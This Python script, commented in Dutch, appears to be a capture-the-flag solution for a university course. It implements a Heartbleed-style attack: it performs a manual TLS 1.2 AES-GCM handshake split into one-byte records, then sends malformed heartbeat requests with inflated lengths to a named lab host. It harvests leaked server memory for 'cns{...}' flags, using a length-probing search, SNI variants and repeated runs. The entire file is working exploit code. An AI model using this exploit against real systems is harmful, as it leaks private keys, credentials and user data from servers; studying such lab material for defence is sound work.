#!/usr/bin/env python3
"""
TLS 1.2 AES-GCM sessie- en recordinspectie met behoud van sseq en active-status.
Werkt nu zoals heartbleed-min.py: handshake gesplitst in 1-byte records,
hartslag-antwoord volledig gelezen over meerdere records.
"""

# python hb_test.py --dlen 65535 --runs 1
import argparse
import hashlib
import hmac
import os
import re
import socket
import struct
import sys
from dataclasses import dataclass

from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = "cns-test.idlab.uantwerpen.be"
PORT = 50021
FLAG_RE = rb"cns\{[^}\r\n]{1,200}\}"


@dataclass
class TlsSessionState:
    cwk: bytes
    swk: bytes
    cwiv: bytes
    swiv: bytes
    cseq: int = 0
    sseq: int = 0
    server_cipher_active: bool = False
    buf: bytearray = None

    def __post_init__(self):
        if self.buf is None:
            self.buf = bytearray()


# ---------- TLS 1.2 PRF + AES-GCM ----------
def prf_sha384(secret: bytes, label: bytes, seed: bytes, length: int) -> bytes:
    out = bytearray()
    a = label + seed
    while len(out) < length:
        a = hmac.new(secret, a, hashlib.sha384).digest()
        out.extend(hmac.new(secret, a + label + seed, hashlib.sha384).digest())
    return bytes(out[:length])


def enc_gcm(ct: int, pt: bytes, wk: bytes, iv: bytes, seq: int) -> bytes:
    en = struct.pack(">Q", seq)
    aad = en + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(pt))
    ct_tag = AESGCM(wk).encrypt(iv + en, pt, aad)
    payload = en + ct_tag
    return bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(payload)) + payload


def dec_gcm(ct: int, pl: bytes, wk: bytes, iv: bytes, seq: int) -> bytes:
    if len(pl) < 24:
        raise ValueError("GCM-payload te kort voor explicit nonce en tag.")
    en, c = pl[:8], pl[8:]
    aad = struct.pack(">Q", seq) + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(c) - 16)
    return AESGCM(wk).decrypt(iv + en, c, aad)


def pubkey_from_cert(cd: bytes):
    clen = int.from_bytes(cd[7:10], "big")
    return x509.load_der_x509_certificate(cd[10 : 10 + clen]).public_key()


# ---------- CRUCIAAL: handshake splitsen in 1-byte records ----------
def send_handshake_split(s: socket.socket, hs_msg: bytes) -> None:
    """Verstuur een handshake-bericht (type+3-byte-len+body) als 1-byte TLS-records.

    Zonder splitsing reset de server bij hartslag-antwoorden >= 128 bytes.
    1-2 byte records werken; 4+ niet. We gebruiken 1-byte voor zekerheid.
    """
    out = bytearray()
    for b in hs_msg:
        out.extend(bytes([0x16, 0x03, 0x03, 0x00, 0x01, b]))
    s.sendall(bytes(out))


def build_ch_hs(sni: str, cr: bytes) -> bytes:
    """ClientHello HANDSHAKE MESSAGE (zonder TLS record header)."""
    suites = b"\x00\x9d"
    hb = b"\x00\x0f\x00\x01\x01"  # heartbeat extensie
    h = sni.encode("ascii")
    entry = b"\x00" + struct.pack(">H", len(h)) + h
    lst = struct.pack(">H", len(entry)) + entry
    sni_ext = b"\x00\x00" + struct.pack(">H", len(lst)) + lst
    exts = struct.pack(">H", len(hb + sni_ext)) + hb + sni_ext
    body = b"\x03\x03" + cr + b"\x00" + struct.pack(">H", len(suites)) + suites + b"\x01\x00" + exts
    return b"\x01" + struct.pack(">I", len(body))[1:] + body


# ---------- Handshake & sleutelafleiding ----------
def _handshake(s: socket.socket, sni: str):
    cr = os.urandom(32)
    tr, buf = bytearray(), bytearray()
    ch_hs = build_ch_hs(sni, cr)
    tr.extend(ch_hs)
    send_handshake_split(s, ch_hs)  # <<< gesplitst versturen

    sr = pk = None
    done = False
    while not done:
        c = s.recv(4096)
        if not c:
            raise ConnectionError("EOF pre-SHD")
        buf.extend(c)
        while len(buf) >= 5:
            ct = buf[0]
            rl = struct.unpack(">H", buf[3:5])[0]
            if len(buf) < 5 + rl:
                break
            d = bytes(buf[5 : 5 + rl])
            del buf[: 5 + rl]
            if ct == 0x16:
                tr.extend(d)
                p = 0
                while p + 4 <= len(d):
                    ht = d[p]
                    hl = int.from_bytes(d[p + 1 : p + 4], "big")
                    if ht == 0x02:
                        sr = d[p + 4 : p + 4 + hl][2:34]
                    elif ht == 0x0B:
                        pk = pubkey_from_cert(d[p : p + 4 + hl])
                    elif ht == 0x0E:
                        done = True
                    p += 4 + hl
            elif ct == 0x15:
                raise ConnectionError(f"Alert: {d.hex()}")
    if not sr or not pk:
        raise ConnectionError("No ServerHello/Cert")
    return sr, pk, tr, cr, buf


def _derive_keys(s: socket.socket, cr: bytes, sr: bytes, pk, tr: bytearray, buf: bytearray) -> TlsSessionState:
    pms = b"\x03\x03" + os.urandom(46)
    enc = pk.encrypt(pms, padding.PKCS1v15())
    cke_hs = b"\x10" + struct.pack(">I", len(enc) + 2)[1:] + struct.pack(">H", len(enc)) + enc
    tr.extend(cke_hs)

    # <<< ClientKeyExchange OOK gesplitst versturen
    send_handshake_split(s, cke_hs)

    m = prf_sha384(pms, b"master secret", cr + sr, 48)
    kb = prf_sha384(m, b"key expansion", sr + cr, 72)
    cwk, swk = kb[0:32], kb[32:64]
    cwiv, swiv = kb[64:68], kb[68:72]

    vd = prf_sha384(m, b"client finished", hashlib.sha384(bytes(tr)).digest(), 12)
    fh = b"\x14" + struct.pack(">I", len(vd))[1:] + vd
    ccs = b"\x14\x03\x03\x00\x01\x01"
    cseq = 0
    fin = enc_gcm(0x16, fh, cwk, cwiv, cseq)
    cseq += 1
    s.sendall(ccs + fin)  # CCS + Finished (Finished is encrypted, niet splitsen)

    return TlsSessionState(
        cwk=cwk, swk=swk, cwiv=cwiv, swiv=swiv,
        cseq=cseq, sseq=0, server_cipher_active=False, buf=buf,
    )


def _to_ascii_full(data: bytes) -> str:
    return "".join(chr(b) if 32 <= b <= 126 else "." for b in data)


def _process_buffer(state: TlsSessionState, out: list, log_prep: bool = False) -> bool:
    """Verwerk alle complete records uit state.buf. Return True als er iets gebeurde."""
    did = False
    while len(state.buf) >= 5:
        ct = state.buf[0]
        rl = struct.unpack(">H", state.buf[3:5])[0]
        if len(state.buf) < 5 + rl:
            break
        d = bytes(state.buf[5 : 5 + rl])
        del state.buf[: 5 + rl]
        if ct == 0x14:
            state.server_cipher_active = True
            state.sseq = 0
            if log_prep:
                print("    [CCS] Server cipher geactiveerd; sseq gereset naar 0")
            did = True
            continue
        if state.server_cipher_active:
            try:
                pl = dec_gcm(ct, d, state.swk, state.swiv, state.sseq)
                state.sseq += 1
            except Exception as exc:
                if log_prep:
                    print(f"    [decrypt-err] ct=0x{ct:02x} seq={state.sseq}: {exc}")
                did = True
                continue
            out.append((ct, pl))
            if log_prep:
                print(f"    [rec] ct=0x{ct:02x} seq={state.sseq - 1} len={len(pl)}")
                if ct == 0x17:
                    print(f"      [0x17 ascii] {_to_ascii_full(pl)}")
                    print(f"      [0x17 hex  ] {pl.hex()}")
            did = True
        else:
            out.append((ct, d))
            did = True
    return did


def _drain_records(s: socket.socket, state: TlsSessionState, timeout: float = 0.25, log_prep: bool = False):
    """Lees en ontsleutel alle beschikbare records tot timeout."""
    s.settimeout(timeout)
    out = []
    while True:
        _process_buffer(state, out, log_prep=log_prep)
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError as exc:
            if log_prep:
                print(f"    [socket-err] {exc}")
            break
        if not c:
            if log_prep:
                print("    [EOF]")
            break
        state.buf.extend(c)
    _process_buffer(state, out, log_prep=log_prep)
    return out


def _read_heartbeat_reply(s: socket.socket, state: TlsSessionState,
                          expected_min: int, timeout: float = 2.0) -> bytes:
    """Lees ALLE 0x18-records (hartslag-antwoord is gesplitst over meerdere records)
    tot we >= expected_min bytes hebben of timeout/EOF."""
    out = bytearray()
    s.settimeout(timeout)
    while True:
        # Verwerk alles wat in buffer zit
        while len(state.buf) >= 5:
            ct = state.buf[0]
            rl = struct.unpack(">H", state.buf[3:5])[0]
            if len(state.buf) < 5 + rl:
                break
            d = bytes(state.buf[5 : 5 + rl])
            del state.buf[: 5 + rl]
            if ct == 0x14:
                state.server_cipher_active = True
                state.sseq = 0
                continue
            if state.server_cipher_active:
                try:
                    pl = dec_gcm(ct, d, state.swk, state.swiv, state.sseq)
                    state.sseq += 1
                except Exception:
                    continue
                if ct == 0x18:
                    out.extend(pl)
                elif ct == 0x15:
                    return bytes(out)
        if len(out) >= expected_min:
            return bytes(out)
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError, OSError):
            return bytes(out)
        if not c:
            return bytes(out)
        state.buf.extend(c)


# ---------- Sessie-inspectie ----------
def probe(
    dlen: int,
    payload: bytes = b"",
    pad: int = 0,
    sni: str | None = None,
    prep_http: bytes | None = None,
    log_prep: bool = False,
):
    sni = sni or HOST
    try:
        with socket.create_connection((HOST, PORT), timeout=5) as s:
            sr, pk, tr, cr, buf = _handshake(s, sni)
            state = _derive_keys(s, cr, sr, pk, tr, buf)

            if prep_http:
                s.sendall(enc_gcm(0x17, prep_http, state.cwk, state.cwiv, state.cseq))
                state.cseq += 1
                prep_recs = _drain_records(s, state, timeout=0.25, log_prep=log_prep)
                for ct, pl in prep_recs:
                    if m := re.search(FLAG_RE, pl):
                        return m.group(0)

            hbp = b"\x01" + struct.pack(">H", dlen) + payload + b"\x00" * pad
            s.sendall(enc_gcm(0x18, hbp, state.cwk, state.cwiv, state.cseq))
            state.cseq += 1

            # Verwacht minstens 3 (header) + dlen (payload) bytes.
            # Padding (>=16 bytes van de server) komt daarna en kan overgeslagen worden.
            res = _read_heartbeat_reply(s, state, expected_min=3 + dlen, timeout=2.0)
            return res if res else None
    except (OSError, ConnectionError):
        return None


def find_max_dlen(sni: str | None = None, verbose: bool = False) -> int:
    if probe(1, sni=sni) is None:
        return 0
    if probe(16384, sni=sni) is not None:
        return 16384
    lo, hi = 1, 16384
    while lo < hi:
        mid = (lo + hi + 1) // 2
        ok = probe(mid, sni=sni) is not None
        if verbose:
            print(f"    dlen={mid} -> {'OK' if ok else 'fail'}")
        if ok:
            lo = mid
        else:
            hi = mid - 1
    return lo


def _print_0x18_dump(idx: int, label: str, run_nr: int, pl: bytes, payload: bytes):
    idx_pos = pl.find(payload) if payload else -1
    print(f"  [0x18 #{idx}] [{label}] run {run_nr} len={len(pl)} payload_len={len(payload)}")
    if payload:
        print(f"    payload_offset: {idx_pos} (0x{idx_pos:02x})" if idx_pos != -1 else "    payload_offset: niet gevonden")
    print(f"    ascii: {_to_ascii_full(pl)}")
    print(f"    hex  : {pl.hex()}")


def harvest(
    dlen: int,
    payload: bytes = b"",
    pad: int = 0,
    sni: str | None = None,
    runs: int = 300,
    label: str = "",
    dump_n: int = 0,
):
    found = set()
    dumped = 0
    for i in range(runs):
        pl = probe(dlen, payload=payload, pad=pad, sni=sni)
        if pl is None:
            continue
        if dumped < dump_n:
            dumped += 1
            _print_0x18_dump(dumped, label, i + 1, pl, payload)
        for m in re.finditer(FLAG_RE, pl):
            flag = m.group(0).decode(errors="replace")
            if flag not in found:
                found.add(flag)
                print(f"  [MATCH] [{label}] run {i + 1}: {flag}")
                return flag
    return None


def sweep_dlens(
    start_dlen: int = 1,
    end_dlen: int = 100,
    payload: bytes = b"",
    sni: str | None = None,
    prep_http: bytes | None = None,
    log_prep: bool = False,
    dump_ok: bool = False,
):
    found = set()
    for dlen in range(start_dlen, end_dlen + 1):
        pl = probe(dlen, payload=payload, sni=sni, prep_http=prep_http, log_prep=log_prep)
        if pl is None:
            print(f"  dlen={dlen:3d} -> fail / geen 0x18")
            continue
        print(f"  dlen={dlen:3d} -> OK (resp_len={len(pl)})")
        if dump_ok:
            print(f"    ascii: {_to_ascii_full(pl)}")
            print(f"    hex  : {pl.hex()}")
        for m in re.finditer(FLAG_RE, pl):
            flag = m.group(0).decode(errors="replace")
            if flag not in found:
                found.add(flag)
                print(f"  [MATCH] dlen={dlen}: {flag}")
                return flag
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dlen", type=int, default=None)
    ap.add_argument("--runs", type=int, default=200)
    ap.add_argument("--sni", default=None)
    ap.add_argument("--payload", default="")
    ap.add_argument("--hex-payload", action="store_true")
    ap.add_argument("--log-prep", action="store_true")
    ap.add_argument("--no-auto", action="store_true")
    ap.add_argument("--dump", type=int, default=0)
    ap.add_argument("--sweep", default=None)
    ap.add_argument("--dump-ok", action="store_true")
    args = ap.parse_args()

    payload = bytes.fromhex(args.payload) if args.hex_payload else args.payload.encode("latin-1")

    if not args.no_auto and not args.dlen:
        print("[*] Auto-detectie max dlen...")
        dlen = find_max_dlen(verbose=True)
        print(f"[*] Max dlen = {dlen}")
    elif args.dlen:
        dlen = args.dlen
    else:
        dlen = 84

    if dlen == 0:
        print("[!] Server accepteert geen enkele dlen.")
        sys.exit(1)

    print(f"\n=== Inspectie dlen={dlen} SNI=default ({args.runs} runs) ===")
    if flag := harvest(dlen, payload=payload, sni=None, runs=args.runs, label="default", dump_n=args.dump):
        print(f"\n>>> Match: {flag}")
        sys.exit(0)

    print(f"\n=== Inspectie dlen={dlen} SNI=legacy.cns.local ({args.runs} runs) ===")
    if flag := harvest(dlen, payload=payload, sni="legacy.cns.local", runs=args.runs, label="legacy.cns.local", dump_n=args.dump):
        print(f"\n>>> Match: {flag}")
        sys.exit(0)

    if args.sweep:
        start_s, end_s = args.sweep.split(":", 1)
        start_dlen, end_dlen = int(start_s), int(end_s)
        http_req = (
            f"GET /flag HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n".encode("ascii")
            if args.log_prep
            else None
        )
        print(f"\n=== Sweep dlen={start_dlen}..{end_dlen} (SNI={args.sni or 'default'}) ===")
        flag = sweep_dlens(
            start_dlen=start_dlen, end_dlen=end_dlen, payload=payload,
            sni=args.sni, prep_http=http_req, log_prep=args.log_prep, dump_ok=args.dump_ok,
        )
        if flag:
            print(f"\n>>> Match: {flag}")
            sys.exit(0)
        print("\n[!] Geen match gevonden in sweep.")
        sys.exit(0)

    print(f"\n=== Inspectie na HTTP GET /flag (SNI=legacy.cns.local, {args.runs // 2} runs) ===")
    http_req = f"GET /flag HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n".encode("ascii")
    dumped_prep = 0
    for i in range(args.runs // 2):
        pl = probe(dlen, payload=payload, sni="legacy.cns.local", prep_http=http_req, log_prep=args.log_prep)
        if pl is not None and dumped_prep < args.dump:
            dumped_prep += 1
            _print_0x18_dump(dumped_prep, "prep_http", i + 1, pl, payload)
        if pl and (m := re.search(FLAG_RE, pl)):
            print(f"  [MATCH] run {i + 1}: {m.group(0).decode(errors='replace')}")
            sys.exit(0)

    print("\n[!] Geen match gevonden.")


if __name__ == "__main__":
    main()